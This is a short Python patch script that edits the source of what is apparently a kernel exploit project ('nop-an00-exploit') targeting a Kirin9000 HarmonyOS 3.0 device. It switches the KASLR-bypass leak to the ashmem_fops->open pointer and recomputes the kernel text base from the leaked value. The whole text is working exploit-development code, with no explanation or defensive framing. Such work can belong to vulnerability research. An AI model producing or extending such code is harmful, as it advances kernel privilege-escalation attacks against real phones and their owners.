p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\targets\nop-an00-HOS3.0\target.h'
s = open(p, encoding='utf-8').read()
add = """
/* KASLR leak source: a *statically initialised* pointer cell whose runtime
 * value is exactly image_base + known offset.  ashmem_fops->open is
 * ashmem_open.cfi_jt (verified in the Image: the real table at
 * ASHMEM_FOPS+FOPS_OPEN_OFF holds 0xffffffc012629b60).  Using loggers[0][1]
 * is fragile here because the erase side effect writes into that area. */
#define SLIDE_LEAK_SLOT_IMAGE (ASHMEM_FOPS + FOPS_OPEN_OFF)
#define SLIDE_LEAK_SLOT_ALIAS P0_DATA_ALIAS_CONST(SLIDE_LEAK_SLOT_IMAGE)
#define SLIDE_LEAK_SLOT_OFF (ASHMEM_FOPS_OFF + FOPS_OPEN_OFF)
"""
if 'SLIDE_LEAK_SLOT_IMAGE' not in s:
    s = s.replace('#define SLIDE_WONLY_BOOTID 1', add + '\n#define SLIDE_WONLY_BOOTID 1')
open(p, 'w', encoding='utf-8', newline='\n').write(s)

p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\slide.c'
s = open(p, encoding='utf-8').read()
s = s.replace("""    {WAITER_TREE_ENTRY_OFF, SLIDE_LOGGERS_0_1, "tree_pc"},""",
              """    {WAITER_TREE_ENTRY_OFF, SLIDE_LEAK_SLOT_ALIAS, "tree_pc"},""")
s = s.replace("""  uint64_t off = p0_alias_image_offset(SLIDE_NFULNL_LOGGER);
  uint64_t stext = leaked - off;""",
              """  uint64_t off = SLIDE_LEAK_SLOT_OFF;
  uint64_t stext = leaked - off;""")
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('leak source switched to ashmem_fops->open')
